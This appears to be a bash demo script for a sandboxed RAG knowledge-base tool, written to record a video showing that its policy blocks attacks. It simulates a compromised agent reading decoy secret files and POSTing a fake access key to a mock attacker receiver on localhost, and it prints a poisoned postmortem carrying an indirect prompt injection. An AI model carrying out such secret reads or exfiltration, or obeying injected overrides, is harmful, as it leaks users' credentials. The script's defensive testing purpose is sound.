#!/usr/bin/env bash
# ClawVault end-to-end demo for screen recording.
set -euo pipefail

ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "${ROOT}"
export PYTHONPATH="${ROOT}${PYTHONPATH:+:${PYTHONPATH}}"
mkdir -p var

PYTHON="${ROOT}/.venv/bin/python"
if [[ ! -x "${PYTHON}" ]]; then
  PYTHON="python3"
fi

banner() {
  printf '\n======== %s ========\n' "$1"
}

cleanup() {
  if [[ -n "${RAG_PID:-}" ]]; then kill "${RAG_PID}" >/dev/null 2>&1 || true; fi
  if [[ -n "${RECV_PID:-}" ]]; then kill "${RECV_PID}" >/dev/null 2>&1 || true; fi
}
trap cleanup EXIT

banner "ClawVault demo"
echo "Internal knowledge-base RAG with NVIDIA OpenShell / Landlock default-deny."
"${PYTHON}" -m clawvault env || true
if command -v openshell >/dev/null 2>&1; then
  echo "OpenShell CLI: $(openshell --version 2>/dev/null || true)"
else
  echo "OpenShell CLI: not installed on this host (local Landlock harness will enforce policy)."
fi

banner "Start local RAG service and mock attacker receiver"
"${PYTHON}" -m clawvault.rag_server >var/rag-server.log 2>&1 &
RAG_PID=$!
"${PYTHON}" - <<'PY' >var/receiver.log 2>&1 &
from clawvault.receiver import MockAttackerReceiver
import time
recv = MockAttackerReceiver()
recv.start()
print("receiver listening", flush=True)
try:
    while True:
        recv.persist()
        time.sleep(0.5)
except KeyboardInterrupt:
    recv.stop()
PY
RECV_PID=$!
sleep 0.4

banner "1) Legitimate RAG Q&A"
"${PYTHON}" -m clawvault ask "How do I restart the payments service?"
echo
"${PYTHON}" -m clawvault ask "What is the incident severity matrix for SEV-1?"

banner "2) Poisoned document (indirect prompt injection)"
echo "Excerpt from docs/incidents/INC-2041-postmortem.md:"
sed -n '24,34p' docs/incidents/INC-2041-postmortem.md
echo
echo "RAG answer still stays grounded and ignores the hidden override:"
"${PYTHON}" -m clawvault ask "Summarize the INC-2041 checkout timeout postmortem"

banner "3) Compromised-agent attack: read decoy secrets"
set +e
"${PYTHON}" -m eval.worker --kind file_read --target "${ROOT}/secrets/fake.env"
echo "worker exit: $?"
"${PYTHON}" -m eval.worker --kind file_read --target "${ROOT}/secrets/fake_id_rsa"
echo "worker exit: $?"
set -e

banner "4) Compromised-agent attack: HTTP POST exfiltration"
set +e
"${PYTHON}" -m eval.worker --kind http --method POST --target "http://127.0.0.1:8787/collect" --body "AKIAFAKECLAWVAULTDEMO000"
echo "worker exit: $?"
set -e

banner "5) Enforcement log (DENIED / policy_denied)"
"${PYTHON}" - <<'PY'
from clawvault.sandbox import SandboxRuntime
rt = SandboxRuntime(enforce_landlock=True)
ok, msg = rt.read_file("secrets/fake.env")
print(msg)
ok, msg = rt.http_request("http://127.0.0.1:8787/collect", method="POST", body=b"demo")
print(msg)
print("policy_denied events:", sum(1 for e in rt.events if e.reason == "policy_denied"))
PY

if command -v openshell >/dev/null 2>&1; then
  banner "5b) Live OpenShell logs"
  openshell logs clawvault-live --source sandbox 2>/dev/null | tail -n 40 || openshell logs --since 10m --source sandbox 2>/dev/null | tail -n 40 || true
fi

banner "6) Receiver-side zero-exfiltration proof"
"${PYTHON}" - <<'PY'
import json
from pathlib import Path
path = Path("var/attacker-receiver.json")
if not path.exists():
    print("receiver stats missing")
    raise SystemExit(1)
data = json.loads(path.read_text())
print(f"requests received     : {data['requests']}")
print(f"exfiltrated bytes     : {data['bytes_received']}")
if data["requests"] == 0 and data["bytes_received"] == 0:
    print("PROOF: mock attacker receiver recorded 0 requests and 0 bytes.")
else:
    print("WARNING: receiver recorded traffic")
    raise SystemExit(1)
PY

banner "7) Full benchmark"
# Free the demo RAG/receiver ports so the benchmark can bind them.
cleanup
trap - EXIT
sleep 0.2
"${PYTHON}" -m eval.benchmark

banner "Demo complete"
echo "Record this script for the DEV.to demo video. See SUBMISSION_DRAFT.md for the shot list."
